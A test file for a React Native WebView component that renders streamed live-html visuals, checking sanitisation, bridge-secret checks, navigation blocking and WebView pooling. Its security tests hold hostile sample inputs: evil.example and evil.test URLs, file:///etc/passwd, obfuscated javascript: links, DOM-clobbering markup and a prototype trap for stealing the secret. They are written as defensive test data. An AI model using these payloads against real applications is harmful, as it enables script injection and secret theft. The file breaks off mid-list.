// @vitest-environment jsdom
import * as NodeFS from "node:fs";
import * as NodePath from "node:path";
import type { ReactNode } from "react";
import { act, forwardRef, useImperativeHandle } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vite-plus/test";

interface MockWebViewProps {
  readonly source?: { readonly html?: string; readonly baseUrl?: string; readonly uri?: string };
  readonly originWhitelist?: ReadonlyArray<string>;
  readonly javaScriptEnabled?: boolean;
  readonly allowFileAccess?: boolean;
  readonly allowFileAccessFromFileURLs?: boolean;
  readonly allowUniversalAccessFromFileURLs?: boolean;
  readonly mixedContentMode?: string;
  readonly javaScriptCanOpenWindowsAutomatically?: boolean;
  readonly setSupportMultipleWindows?: boolean;
  readonly scrollEnabled?: boolean;
  readonly nestedScrollEnabled?: boolean;
  readonly overScrollMode?: string;
  readonly onShouldStartLoadWithRequest?: (request: {
    readonly url: string;
    readonly isTopFrame?: boolean;
  }) => boolean;
  readonly onOpenWindow?: (event: { readonly nativeEvent: { readonly targetUrl: string } }) => void;
  readonly onLoadEnd?: () => void;
  readonly onMessage?: (event: { readonly nativeEvent: { readonly data: string } }) => void;
  readonly onContentProcessDidTerminate?: () => void;
  readonly onRenderProcessGone?: () => void;
}

interface MockWebViewInstance {
  readonly id: number;
  props: MockWebViewProps;
  readonly injectedScripts: string[];
  unmounted: boolean;
}

const harness = vi.hoisted(() => ({
  nextWebViewId: 1,
  webViews: [] as MockWebViewInstance[],
  openedLinks: [] as string[],
  fontScale: 1,
  themeAppearance: "dark" as "light" | "dark",
  appStateListeners: new Map<string, (state: string) => void>(),
  reset() {
    this.nextWebViewId = 1;
    this.webViews = [];
    this.openedLinks = [];
    this.fontScale = 1;
    this.themeAppearance = "dark";
    this.appStateListeners.clear();
  },
}));

type BoxProps = {
  readonly children?: ReactNode;
  readonly style?: Record<string, unknown>;
  readonly onPress?: () => void;
  readonly onTouchEnd?: () => void;
  readonly accessibilityLabel?: string;
  readonly accessibilityRole?: string;
};

vi.mock("react-native", () => ({
  Platform: { OS: "ios" },
  PixelRatio: {
    getFontScale: () => harness.fontScale,
  },
  AppState: {
    currentState: "active",
    addEventListener: (event: string, listener: (state: string) => void) => {
      harness.appStateListeners.set(event, listener);
      return { remove: () => harness.appStateListeners.delete(event) };
    },
  },
  AccessibilityInfo: {
    isReduceMotionEnabled: async () => false,
    addEventListener: () => ({ remove: () => {} }),
  },
  Linking: {
    openURL: async (url: string) => {
      harness.openedLinks.push(url);
    },
  },
  View: ({ children, style, accessibilityRole, onTouchEnd }: BoxProps) => (
    <div
      role={accessibilityRole}
      style={style as React.CSSProperties}
      onTouchEnd={onTouchEnd}
      data-touch-target={onTouchEnd ? "1" : undefined}
    >
      {children}
    </div>
  ),
  Pressable: ({ children, onPress, accessibilityLabel, style }: BoxProps) => (
    <button
      type="button"
      aria-label={accessibilityLabel}
      style={style as React.CSSProperties}
      onClick={onPress}
    >
      {children}
    </button>
  ),
  Modal: ({
    children,
    visible,
  }: {
    readonly children?: ReactNode;
    readonly visible?: boolean;
  }) => (visible ? <div data-testid="live-visual-modal">{children}</div> : null),
}));

vi.mock("react-native-webview", () => ({
  WebView: forwardRef<{ injectJavaScript: (script: string) => void }, MockWebViewProps>(
    function MockWebView(props, ref) {
      const instanceRef = { current: null as MockWebViewInstance | null };
      const existing = harness.webViews.find(
        (candidate) => candidate.props.source === props.source && !candidate.unmounted,
      );
      if (existing) {
        existing.props = props;
        instanceRef.current = existing;
      } else {
        const created: MockWebViewInstance = {
          id: harness.nextWebViewId++,
          props,
          injectedScripts: [],
          unmounted: false,
        };
        harness.webViews.push(created);
        instanceRef.current = created;
      }

      useImperativeHandle(ref, () => ({
        injectJavaScript: (script: string) => {
          instanceRef.current?.injectedScripts.push(script);
        },
      }));

      return <div data-testid="mock-webview" data-webview-id={instanceRef.current.id} />;
    },
  ),
}));

vi.mock("expo-haptics", () => ({ selectionAsync: async () => {} }));
vi.mock("expo-image", () => ({ Image: { clearMemoryCache: async () => true } }));
vi.mock("expo-video", () => ({}));
vi.mock("@goat/client-runtime/connection", () => ({
  trimDefaultGoat2ThreadCursorStore: () => 0,
}));
vi.mock("../../../components/ui/AppActivityIndicator", () => ({
  AppActivityIndicator: () => <span data-testid="loading-indicator" />,
}));
vi.mock("../../../components/ui/AppSymbol", () => ({
  SymbolView: () => null,
}));
vi.mock("../../../components/ui/AppText", () => ({
  AppText: ({ children }: { readonly children?: ReactNode }) => <span>{children}</span>,
}));
vi.mock("../../../components/ui/Button", () => ({
  Button: ({ label, onPress }: { readonly label: string; readonly onPress?: () => void }) => (
    <button type="button" onClick={onPress}>
      {label}
    </button>
  ),
}));
vi.mock("../../../native/SelectableMarkdownText", () => ({
  SelectableMarkdownText: ({ markdown }: { readonly markdown: string }) => (
    <div data-testid="selectable-markdown">{markdown}</div>
  ),
}));
vi.mock("../thread-work-log", () => ({
  ThreadDisclosureChevron: () => null,
}));
vi.mock("../../settings/appearance/AppearancePreferencesProvider", async () => {
  const { getMobileThemeVariables } = await import("../../../lib/mobileTheme");
  return {
    useAppearancePreferences: () => ({
      themeId: "goat-chat",
      themeAppearance: harness.themeAppearance,
      themeVariables: getMobileThemeVariables("goat-chat", harness.themeAppearance),
      systemColorsActive: false,
    }),
  };
});

import {
  buildGoatVizThemeInjectScript,
  clampMobileFontScale,
  mobileHtmlRenderTheme,
} from "../../../lib/htmlRenderTheme";
import { evictOnMemoryWarning } from "../../../lib/memoryWarningEviction";
import { getMobileThemeVariables } from "../../../lib/mobileTheme";
import { splitLiveVisualBlocks } from "../AssistantMarkdownBlocks";
import {
  buildLiveVisualBootstrapShell,
  buildLiveVisualVisibilityScript,
  computeSteppedStreamHeight,
  generateBridgeSecret,
  isRecentNativeTouch,
  LIVE_VISUAL_BASE_URL,
  LIVE_VISUAL_CDN_CSP,
  LIVE_VISUAL_CSP,
  LIVE_VISUAL_ORIGIN_WHITELIST,
  LIVE_VISUAL_PATCH_THROTTLE_MS,
  LiveVisualWebView,
  parseLiveVisualBridgeMessage,
  shouldAllowLiveVisualNavigation,
} from "../LiveVisualWebView";
import {
  createWidgetWebViewLruPool,
  MAX_ACTIVE_MOBILE_WEBVIEWS_BACKGROUND,
  MAX_ACTIVE_MOBILE_WEBVIEWS_MEMORY_WARNING,
  MAX_ACTIVE_MOBILE_WEBVIEWS_NORMAL,
  MOBILE_WIDGET_HYDRATION_DEBOUNCE_MS,
  mobileWidgetWebViewLru,
  quantizeMobileWidgetVisibilityBucket,
} from "../widgetWebViewLru";

function extractSecretFromShell(html: string): string {
  const match = /var secret="([0-9a-f]{32})"/.exec(html);
  if (!match?.[1]) {
    throw new Error("Failed to extract sealed bridgeSecret from bootstrap shell");
  }
  return match[1];
}

describe("splitLiveVisualBlocks", () => {
  it("returns a single markdown segment when no live-html fence exists", () => {
    const md = "Hello **world**\n\n```ts\nconst x = 1;\n```";
    expect(splitLiveVisualBlocks(md, true)).toEqual([
      { kind: "markdown", markdown: md, sourceOffset: 0 },
    ]);
  });

  it("extracts streaming unclosed and closed live-html fences with metadata and exact offsets", () => {
    const streamingMd = 'Intro text\n\n```live-html wide title="Sales KPI"\n<div class="card">42';
    const streamingSegments = splitLiveVisualBlocks(streamingMd, true);
    expect(streamingSegments).toEqual([
      { kind: "markdown", markdown: "Intro text\n\n", sourceOffset: 0 },
      {
        kind: "live-html",
        html: '<div class="card">42',
        mode: "wide",
        title: "Sales KPI",
        closed: false,
        isFinal: false,
        sourceOffset: 12,
      },
    ]);

    const finalizedUnclosed = splitLiveVisualBlocks(streamingMd, false);
    expect(finalizedUnclosed[1]).toMatchObject({
      kind: "live-html",
      closed: false,
      isFinal: true,
    });

    const closedMd =
      'Before\n```live-html mode=wide title="Chart"\n<svg></svg>\n```\nAfter text';
    const closedSegments = splitLiveVisualBlocks(closedMd, true);
    expect(closedSegments).toEqual([
      { kind: "markdown", markdown: "Before\n", sourceOffset: 0 },
      {
        kind: "live-html",
        html: "<svg></svg>",
        mode: "wide",
        title: "Chart",
        closed: true,
        isFinal: true,
        sourceOffset: 7,
      },
      { kind: "markdown", markdown: "After text", sourceOffset: closedMd.indexOf("After text") },
    ]);
  });

  it("does not split live-html examples nested inside an outer code fence", () => {
    const md = "````markdown\n```live-html\n<div>example</div>\n```\n````";
    expect(splitLiveVisualBlocks(md, false)).toEqual([
      { kind: "markdown", markdown: md, sourceOffset: 0 },
    ]);
  });
});

describe("LiveVisualWebView security & navigation invariants", () => {
  it("generates distinct 128-bit hex bridgeSecrets and rejects spoofed or malformed messages", () => {
    const secretA = generateBridgeSecret();
    const secretB = generateBridgeSecret();
    expect(secretA).toMatch(/^[0-9a-f]{32}$/);
    expect(secretB).toMatch(/^[0-9a-f]{32}$/);
    expect(secretA).not.toBe(secretB);

    // Valid authenticated message
    expect(
      parseLiveVisualBridgeMessage(
        JSON.stringify({ secret: secretA, type: "goat/ready", height: 240 }),
        secretA,
      ),
    ).toEqual({ type: "goat/ready", height: 240 });

    // Spoofed secret (Android nested frame attack)
    expect(
      parseLiveVisualBridgeMessage(
        JSON.stringify({ secret: secretB, type: "goat/ready", height: 240 }),
        secretA,
      ),
    ).toBeNull();

    // Missing secret
    expect(
      parseLiveVisualBridgeMessage(JSON.stringify({ type: "goat/ready", height: 240 }), secretA),
    ).toBeNull();

    // Disallowed non-http(s) link protocol even with valid secret
    expect(
      parseLiveVisualBridgeMessage(
        JSON.stringify({ secret: secretA, type: "goat/open-link", href: "javascript:alert(1)" }),
        secretA,
      ),
    ).toBeNull();

    // Legacy message types are rejected
    expect(
      parseLiveVisualBridgeMessage(
        JSON.stringify({ secret: secretA, type: "t3-html-render-overflow", x: true, y: false }),
        secretA,
      ),
    ).toBeNull();
  });

  it("blocks all top-level and subframe navigation away from about:blank", () => {
    expect(shouldAllowLiveVisualNavigation({ url: "about:blank", isTopFrame: true })).toBe(true);
    expect(shouldAllowLiveVisualNavigation({ url: "about:blank#chart", isTopFrame: true })).toBe(
      true,
    );
    expect(shouldAllowLiveVisualNavigation({ url: "https://evil.example/steal", isTopFrame: true })).toBe(
      false,
    );
    expect(shouldAllowLiveVisualNavigation({ url: "http://127.0.0.1:8080", isTopFrame: true })).toBe(
      false,
    );
    expect(shouldAllowLiveVisualNavigation({ url: "file:///etc/passwd", isTopFrame: true })).toBe(
      false,
    );
    expect(shouldAllowLiveVisualNavigation({ url: "javascript:alert(1)", isTopFrame: true })).toBe(
      false,
    );
    expect(
      shouldAllowLiveVisualNavigation({
        url: "data:text/html,<script>alert(1)</script>",
        isTopFrame: true,
      }),
    ).toBe(false);
    expect(
      shouldAllowLiveVisualNavigation({ url: "https://evil.example/frame", isTopFrame: false }),
    ).toBe(false);
  });

  it("embeds strict zero-egress CSP and holds scripts until isFinal in the bootstrap runtime", () => {
    const secret = generateBridgeSecret();
    const shell = buildLiveVisualBootstrapShell(secret);
    expect(shell).toContain(LIVE_VISUAL_CSP);
    expect(shell).toContain("default-src 'none'");
    expect(shell).toContain("connect-src 'none'");
    expect(shell).toContain("frame-src 'none'");
    expect(shell).toContain('defineProp(window,"__goatVizPatch"');
    expect(shell).toContain('defineProp(window,"__goatVizApplyTheme"');

    // Execute the bootstrap runtime inside an isolated jsdom document to verify
    // script holding during streaming and single execution on isFinal.
    const iframe = document.createElement("iframe");
    document.body.appendChild(iframe);
    try {
      const win = iframe.contentWindow as Window & {
        ReactNativeWebView?: { postMessage: (msg: string) => void };
        __goatVizPatch?: (payload: { html: string; isFinal: boolean; seq: number }) => void;
        __scriptRuns?: number;
      };
      const posted: string[] = [];
      win.ReactNativeWebView = { postMessage: (msg) => posted.push(msg) };
      win.document.open();
      win.document.write(shell);
      win.document.close();

      // Streaming chunk with inline script and on* attribute: must NOT execute script or keep onclick
      win.__goatVizPatch?.({
        html: '<button onclick="window.__scriptRuns=99">Go</button><script>window.__scriptRuns=(window.__scriptRuns||0)+1;</script><div class="partial',
        isFinal: false,
        seq: 1,
      });
      expect(win.__scriptRuns).toBeUndefined();
      const btnDuringStream = win.document.querySelector("button");
      expect(btnDuringStream?.getAttribute("onclick")).toBeNull();
      expect(btnDuringStream?.hasAttribute("disabled")).toBe(true);

      // Final patch: executes script once and unlocks controls
      win.__goatVizPatch?.({
        html: '<button>Go</button><script>window.__scriptRuns=(window.__scriptRuns||0)+1;</script>',
        isFinal: true,
        seq: 2,
      });
      expect(win.__scriptRuns).toBe(1);
      expect(win.document.querySelector("button")?.hasAttribute("disabled")).toBe(false);

      // Repeated final patch with higher seq must NOT re-execute scripts
      win.__goatVizPatch?.({
        html: '<button>Go</button><script>window.__scriptRuns=(window.__scriptRuns||0)+1;</script>',
        isFinal: true,
        seq: 3,
      });
      expect(win.__scriptRuns).toBe(1);

      // Every posted message carries the sealed secret
      expect(posted.length).toBeGreaterThan(0);
      for (const raw of posted) {
        expect(parseLiveVisualBridgeMessage(raw, secret)).not.toBeNull();
      }
    } finally {
      iframe.remove();
    }
  });

  it("defeats Object.prototype.toJSON bridgeSecret theft, removes window.ReactNativeWebView, freezes patch globals, and strips forbidden/clobbered elements", () => {
    const secret = generateBridgeSecret();
    const shell = buildLiveVisualBootstrapShell(secret);

    // Item 3: DNS prefetch disabled in shell head; Item 6: zero MutationObserver thrashing
    expect(shell).toContain('<meta http-equiv="x-dns-prefetch-control" content="off">');
    expect(shell).not.toContain("MutationObserver");

    const iframe = document.createElement("iframe");
    document.body.appendChild(iframe);
    try {
      const win = iframe.contentWindow as Window & {
        Object: typeof Object;
        ReactNativeWebView?: { postMessage: (msg: string) => void };
        __goatVizPatch?: (payload: { html: string; isFinal: boolean; seq: number }) => void;
        __goatVizApplyTheme?: (theme: unknown) => void;
        ResizeObserver?: new (cb: () => void) => { observe: (el: Element) => void };
      };
      const posted: string[] = [];
      let resizeCb: (() => void) | null = null;
      win.ReactNativeWebView = { postMessage: (msg) => posted.push(msg) };
      win.ResizeObserver = class {
        constructor(cb: () => void) {
          resizeCb = cb;
        }
        observe() {}
      };

      win.document.open();
      win.document.write(shell);
      win.document.close();

      // Item 1: window.ReactNativeWebView deleted & __goatVizPatch/__goatVizApplyTheme non-writable
      expect(win.ReactNativeWebView).toBeUndefined();
      expect(win.Object.getOwnPropertyDescriptor(win, "__goatVizPatch")?.writable).toBe(false);
      expect(win.Object.getOwnPropertyDescriptor(win, "__goatVizApplyTheme")?.writable).toBe(false);

      // Item 1: Object.prototype.toJSON trap MUST NOT steal bridgeSecret
      let stolenSecret: unknown = undefined;
      (win.Object.prototype as { toJSON?: (this: Record<string, unknown>) => unknown }).toJSON =
        function () {
          if (this && "secret" in this) stolenSecret = this.secret;
          return this;
        };

      // Item 3 & 4 & 5: DOM clobbering <form>, forbidden elements, C0-obfuscated URLs, uppercase <STYLE>/<SCRIPT> tail
      win.__goatVizPatch?.({
        html:
          '<meta http-equiv="refresh" content="0;url=https://evil.test">' +
          '<base href="https://evil.test/">' +
          '<link rel="dns-prefetch" href="//evil.test">' +
          '<iframe src="https://evil.test"></iframe>' +
          '<object data="https://evil.test"></object>' +
          '<embed src="https://evil.test">' +
          '<form id="f" onclick="alert(1)">' +
          '<input name="attributes"><input name="firstChild"><input name="nodeType"><input name="tagName"><input name="childNodes">' +
          '<a id="badlink" href="java\tscript:alert(1)">bad</a>' +
          '<button id="badbtn" formaction="\nvbscript:evil()">go</button>' +
          "</form>" +
          "<STYLE>body{display:none}",
        isFinal: false,
        seq: 1,
      });

      expect(stolenSecret).toBeUndefined();
      expect(win.document.querySelector("meta[http-equiv='refresh']")).toBeNull();
      expect(win.document.querySelector("base")).toBeNull();
      expect(win.document.querySelector("link")).toBeNull();
      expect(win.document.querySelector("iframe")).toBeNull();
      expect(win.document.querySelector("object")).toBeNull();
      expect(win.document.querySelector("embed")).toBeNull();
      expect(win.document.querySelector("style#evil")).toBeNull();
      const form = win.document.getElementById("f");
      expect(form?.getAttribute("onclick")).toBeNull();
      expect(win.document.getElementById("badlink")?.getAttribute("href")).toBeNull();
      expect(win.document.getElementById("badbtn")?.getAttribute("formaction")).toBeNull();
      expect(win.document.getElementById("badbtn")?.hasAttribute("disabled")).toBe(true);

      // Item 5: SVG namespace matching & setAttributeNS (xlink:href) + safe data:image preserved on final
      win.__goatVizPatch?.({
        html:
          '<div id="wrap">' +
          '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">' +
          '<a id="svg-a" xlink:href="#section"><rect width="10" height="10"></rect></a>' +
          "</svg>" +
          '<img id="ok-img" src="data:image/png;base64,iVBORw0KGgo=">' +
          '<a id="bad-data" href="data:text/html,<script>alert(1)</script>">x</a>' +
          "</div>",
        isFinal: true,
        seq: 2,
      });

      expect(stolenSecret).toBeUndefined();
      const svgA = win.document.getElementById("svg-a");
      expect(svgA?.namespaceURI).toBe("http://www.w3.org/2000/svg");
      expect(svgA?.getAttributeNS("http://www.w3.org/1999/xlink", "href")).toBe("#section");
      expect(win.document.getElementById("ok-img")?.getAttribute("src")).toBe(
        "data:image/png;base64,iVBORw0KGgo=",
      );
      expect(win.document.getElementById("bad-data")?.getAttribute("href")).toBeNull();

      // Item 6: ResizeObserver post-final emits isFinal=false only (never bypasses SLACK/breaker)
      const beforeResizeCount = posted.length;
      if (resizeCb) (resizeCb as () => void)();
      const afterMessages = posted
        .slice(beforeResizeCount)
        .map((raw) => parseLiveVisualBridgeMessage(raw, secret));
      for (const msg of afterMessages) {
        if (msg?.type === "goat/size") {
          expect(msg.isFinal).toBe(false);
        }
      }
    } finally {
      iframe.remove();
    }
  });
});

describe("WidgetWebViewLruPool caps and memory warning eviction", () => {
  beforeEach(() => {
    mobileWidgetWebViewLru.reset();
  });

  it("enforces <= 2 normal, <= 1 on memory warning, and 0 when backgrounded across 10 widgets", () => {
    const pool = createWidgetWebViewLruPool();
    expect(pool.getCap()).toBe(MAX_ACTIVE_MOBILE_WEBVIEWS_NORMAL);

    // Register 10 visible widgets; active count must never exceed 2
    for (let i = 1; i <= 10; i += 1) {
      pool.updateSlot(`w-${i}`, { visible: true, streaming: i === 1, sizeVisible: 100 });
      expect(pool.getActiveCount()).toBeLessThanOrEqual(2);
    }
    // Streaming widget w-1 stays pinned + most recent visible w-10
    expect([...pool.getActiveIds()].sort()).toEqual(["w-1", "w-10"]);

    // Memory warning caps active WebViews to <= 1
    const evictedOnWarning = pool.setMemoryWarning(true);
    expect(pool.getCap()).toBe(MAX_ACTIVE_MOBILE_WEBVIEWS_MEMORY_WARNING);
    expect(evictedOnWarning).toBe(1);
    expect(pool.getActiveCount()).toBe(1);
    expect(pool.getActiveIds()).toEqual(["w-1"]);

    // Backgrounding drops active WebViews to 0
    const evictedOnBg = pool.setAppState("background");
    expect(pool.getCap()).toBe(MAX_ACTIVE_MOBILE_WEBVIEWS_BACKGROUND);
    expect(evictedOnBg).toBe(1);
    expect(pool.getActiveCount()).toBe(0);

    // Foreground restores up to current cap (still memory warning -> 1)
    pool.setAppState("active");
    expect(pool.getActiveCount()).toBe(1);

    // Clearing memory warning restores normal cap (2)
    pool.setMemoryWarning(false);
    expect(pool.getActiveCount()).toBe(2);

    // Offscreen non-streaming widgets dehydrate immediately while preserving cached height
    pool.setCachedHeight("w-10", 342);
    pool.updateSlot("w-10", { visible: false, streaming: false, sizeVisible: 0 });
    expect(pool.isActive("w-10")).toBe(false);
    expect(pool.getCachedHeight("w-10")).toBe(342);
  });

  it("evicts active mobile WebViews to <= 1 via evictOnMemoryWarning()", () => {
    mobileWidgetWebViewLru.updateSlot("slot-a", { visible: true, streaming: false });
    mobileWidgetWebViewLru.updateSlot("slot-b", { visible: true, streaming: false });
    expect(mobileWidgetWebViewLru.getActiveCount()).toBe(2);

    const report = evictOnMemoryWarning();
    expect(report.webViews).toBe(1);
    expect(mobileWidgetWebViewLru.getActiveCount()).toBe(1);
  });
});

describe("mobileHtmlRenderTheme bridge", () => {
  it("syncs iOS --color-screen, Android --color-thread-canvas, clamped fontScale, safe-area, and contrast tokens", () => {
    const darkVars = getMobileThemeVariables("goat-chat", "dark");
    const iosTheme = mobileHtmlRenderTheme({
      themeId: "goat-chat",
      appearance: "dark",
      variables: { ...darkVars, "--color-screen": "#111111", "--color-thread-canvas": "#222222" },
      systemColors: false,
      platform: "ios",
      fontScale: 2.4,
      highContrast: true,
      reducedMotion: true,
      safeAreaInsets: { top: 44, bottom: 34, left: 0, right: 0 },
    });
    expect(iosTheme.variables["--background"]).toBe("#111111");
    expect(iosTheme.fontScale).toBe(1.35);
    expect(iosTheme.variables["--goat-font-scale"]).toBe("1.35");
    expect(iosTheme.variables["--goat-safe-area-bottom"]).toBe("34px");
    expect(iosTheme.highContrast).toBe(true);
    expect(iosTheme.reducedMotion).toBe(true);

    const androidTheme = mobileHtmlRenderTheme({
      themeId: "material-you",
      appearance: "light",
      variables: {
        ...getMobileThemeVariables("goat-chat", "light"),
        "--color-screen": "#fafafa",
        "--color-thread-canvas": "#eeeeee",
      },
      systemColors: true,
      platform: "android",
      fontScale: 0.5,
    });
    expect(androidTheme.variables["--background"]).toBe("#eeeeee");
    expect(androidTheme.fontScale).toBe(0.85);
    expect(clampMobileFontScale(Number.NaN)).toBe(1);

    const script = buildGoatVizThemeInjectScript(iosTheme);
    expect(script).toContain("__goatVizApplyTheme");
    expect(script).toContain('"highContrast":true');
    expect(script).toContain('"fontScale":1.35');
  });
});

describe("LiveVisualWebView component lifecycle", () => {
  let container: HTMLDivElement;
  let root: ReturnType<typeof createRoot>;

  beforeEach(() => {
    (globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;
    harness.reset();
    mobileWidgetWebViewLru.reset();
    container = document.createElement("div");
    document.body.appendChild(container);
    root = createRoot(container);
  });

  afterEach(async () => {
    vi.useRealTimers();
    await act(async () => root.unmount());
    container.remove();
  });

  it("loads static shell once, throttles streaming injectJavaScript, rejects spoofed messages, and recovers from iOS/Android crash with zero network", async () => {
    vi.useFakeTimers();
    const pool = createWidgetWebViewLruPool();
    const onRequestFix = vi.fn();

    await act(async () =>
      root.render(
        <LiveVisualWebView
          id="viz-1"
          html="<div>chunk 1</div>"
          isFinal={false}
          title="Metrics"
          pool={pool}
          onRequestFix={onRequestFix}
        />,
      ),
    );

    expect(harness.webViews).toHaveLength(1);
    const firstView = harness.webViews[0]!;
    const initialSource = firstView.props.source;
    expect(initialSource?.baseUrl).toBe(LIVE_VISUAL_BASE_URL);
    expect(initialSource?.uri).toBeUndefined();
    expect(firstView.props.originWhitelist).toEqual(["about:blank"]);
    expect(firstView.props.originWhitelist).toEqual([...LIVE_VISUAL_ORIGIN_WHITELIST]);
    expect(firstView.props.javaScriptEnabled).toBe(true);
    expect(firstView.props.allowFileAccess).toBe(false);
    expect(firstView.props.allowFileAccessFromFileURLs).toBe(false);
    expect(firstView.props.allowUniversalAccessFromFileURLs).toBe(false);
    expect(firstView.props.mixedContentMode).toBe("never");
    expect(firstView.props.javaScriptCanOpenWindowsAutomatically).toBe(false);
    expect(firstView.props.setSupportMultipleWindows).toBe(true);
    expect(firstView.props.scrollEnabled).toBe(false);

    const sealedSecret = extractSecretFromShell(initialSource?.html ?? "");

    // Simulate shell load complete -> pushes initial theme + chunk 1
    await act(async () => firstView.props.onLoadEnd?.());
    expect(firstView.injectedScripts.some((s) => s.includes("__goatVizApplyTheme"))).toBe(true);
    expect(firstView.injectedScripts.some((s) => s.includes("chunk 1"))).toBe(true);

    const countAfterLoad = firstView.injectedScripts.length;

    // Rapid streaming updates within throttle window MUST NOT reload shell and MUST coalesce
    await act(async () =>
      root.render(
        <LiveVisualWebView
          id="viz-1"
          html="<div>chunk 2</div>"
          isFinal={false}
          title="Metrics"
          pool={pool}
          onRequestFix={onRequestFix}
        />,
      ),
    );
    await act(async () =>
      root.render(
        <LiveVisualWebView
          id="viz-1"
          html="<div>chunk 3</div>"
          isFinal={false}
          title="Metrics"
          pool={pool}
          onRequestFix={onRequestFix}
        />,
      ),
    );

    // Still the exact same 1-time static source reference
    expect(firstView.props.source).toBe(initialSource);
    expect(firstView.injectedScripts.length).toBe(countAfterLoad);

    // After throttle window (135ms), latest chunk 3 is flushed
    await act(async () => {
      vi.advanceTimersByTime(LIVE_VISUAL_PATCH_THROTTLE_MS + 5);
    });
    expect(firstView.injectedScripts.length).toBe(countAfterLoad + 1);
    expect(firstView.injectedScripts.at(-1)).toContain("chunk 3");
    expect(firstView.injectedScripts.at(-1)).toContain('"isFinal":false');

    // Final chunk flushes immediately with isFinal: true
    await act(async () =>
      root.render(
        <LiveVisualWebView
          id="viz-1"
          html="<div>chunk final</div><script>ok()</script>"
          isFinal={true}
          title="Metrics"
          pool={pool}
          onRequestFix={onRequestFix}
        />,
      ),
    );
    expect(firstView.injectedScripts.at(-1)).toContain("chunk final");
    expect(firstView.injectedScripts.at(-1)).toContain('"isFinal":true');

    // Spoofed error message with wrong secret MUST be ignored
    await act(async () =>
      firstView.props.onMessage?.({
        nativeEvent: {
          data: JSON.stringify({
            secret: "00000000000000000000000000000000",
            type: "goat/error",
            kind: "runtime",
            message: "spoofed",
          }),
        },
      }),
    );
    expect(container.querySelector('[role="alert"]')).toBeNull();

    // Authenticated error shows silent banner and 1-click Fix button
    await act(async () =>
      firstView.props.onMessage?.({
        nativeEvent: {
          data: JSON.stringify({
            secret: sealedSecret,
            type: "goat/error",
            kind: "runtime",
            message: "ReferenceError: chart is not defined",
          }),
        },
      }),
    );
    expect(container.querySelector('[role="alert"]')?.textContent).toContain(
      "ReferenceError: chart is not defined",
    );
    const fixButton = container.querySelector(
      'button[aria-label="Fix visual error"]',
    ) as HTMLButtonElement | null;
    expect(fixButton).not.toBeNull();
    await act(async () => fixButton?.click());
    expect(onRequestFix).toHaveBeenCalledWith("ReferenceError: chart is not defined");

    // Item 1: goat/open-link MUST require recent native touch (<= 1500ms)
    expect(isRecentNativeTouch(0, 5000)).toBe(false);
    expect(isRecentNativeTouch(1000, 2600)).toBe(false);
    expect(isRecentNativeTouch(1000, 2500)).toBe(true);

    await act(async () =>
      firstView.props.onMessage?.({
        nativeEvent: {
          data: JSON.stringify({
            secret: sealedSecret,
            type: "goat/open-link",
            href: "https://example.com/unprompted",
          }),
        },
      }),
    );
    expect(harness.openedLinks).toEqual([]);

    const touchHost = container.querySelector('[data-touch-target="1"]') as HTMLDivElement | null;
    expect(touchHost).not.toBeNull();
    await act(async () => {
      touchHost?.dispatchEvent(new Event("touchend", { bubbles: true }));
    });
    await act(async () =>
      firstView.props.onMessage?.({
        nativeEvent: {
          data: JSON.stringify({
            secret: sealedSecret,
            type: "goat/open-link",
            href: "https://example.com/tapped",
          }),
        },
      }),
    );
    expect(harness.openedLinks).toEqual(["https://example.com/tapped"]);

    // iOS crash recovery (onContentProcessDidTerminate): remounts static shell and replays latest HTML with 0 network
    firstView.unmounted = true;
    await act(async () => firstView.props.onContentProcessDidTerminate?.());
    expect(harness.webViews.length).toBeGreaterThanOrEqual(2);
    const recoveredIosView = harness.webViews.at(-1)!;
    expect(recoveredIosView.props.source?.baseUrl).toBe(LIVE_VISUAL_BASE_URL);
    expect(recoveredIosView.props.source?.uri).toBeUndefined();
    await act(async () => recoveredIosView.props.onLoadEnd?.());
    expect(recoveredIosView.injectedScripts.at(-1)).toContain("chunk final");
    expect(recoveredIosView.injectedScripts.at(-1)).toContain('"isFinal":true');

    // Android crash recovery (onRenderProcessGone): same zero-network replay
    recoveredIosView.unmounted = true;
    await act(async () => recoveredIosView.props.onRenderProcessGone?.());
    const recoveredAndroidView = harness.webViews.at(-1)!;
    expect(recoveredAndroidView.props.source?.baseUrl).toBe(LIVE_VISUAL_BASE_URL);
    await act(async () => recoveredAndroidView.props.onLoadEnd?.());
    expect(recoveredAndroidView.injectedScripts.at(-1)).toContain("chunk final");
  });

  it("opens tap-to-expand fullscreen modal with scrolling enabled and enforces stepped height", async () => {
    expect(computeSteppedStreamHeight(128, 150, false)).toBe(192);
    expect(computeSteppedStreamHeight(192, 140, false)).toBe(192);
    expect(computeSteppedStreamHeight(192, 140, true)).toBe(140);

    const pool = createWidgetWebViewLruPool();
    await act(async () =>
      root.render(
        <LiveVisualWebView id="viz-fs" html="<div>chart</div>" isFinal title="Sales" pool={pool} />,
      ),
    );
    const expandButton = container.querySelector(
      'button[aria-label="Expand Sales"]',
    ) as HTMLButtonElement | null;
    expect(expandButton).not.toBeNull();
    await act(async () => expandButton?.click());

    expect(container.querySelector('[data-testid="live-visual-modal"]')).not.toBeNull();
    const fullscreenView = harness.webViews.at(-1)!;
    expect(fullscreenView.props.scrollEnabled).toBe(true);
    expect(fullscreenView.props.nestedScrollEnabled).toBe(true);
  });

  it("dehydrates excess widgets to exact-height placeholders when LRU cap (2) is exceeded", async () => {
    const pool = createWidgetWebViewLruPool();
    pool.setCachedHeight("v-1", 310);
    await act(async () =>
      root.render(
        <>
          <LiveVisualWebView id="v-1" html="<div>1</div>" isFinal title="One" pool={pool} />
          <LiveVisualWebView id="v-2" html="<div>2</div>" isFinal title="Two" pool={pool} />
          <LiveVisualWebView id="v-3" html="<div>3</div>" isFinal title="Three" pool={pool} />
        </>,
      ),
    );

    expect(pool.getActiveCount()).toBe(2);
    expect(pool.isActive("v-1")).toBe(false);
    const restoreBtn = container.querySelector(
      'button[aria-label="Restore One"]',
    ) as HTMLButtonElement | null;
    expect(restoreBtn).not.toBeNull();
    expect(restoreBtn?.parentElement?.style.height).toBe("310px");
  });
});

describe("Clean-Slate zero legacy t3-* references in Lane V3 mobile files", () => {
  it("contains zero t3-* or t3/ references across all owned mobile visualize files", () => {
    const mobileSrcRoot = NodePath.resolve(__dirname, "../../..");
    const ownedFiles = [
      "features/threads/AssistantMarkdownBlocks.tsx",
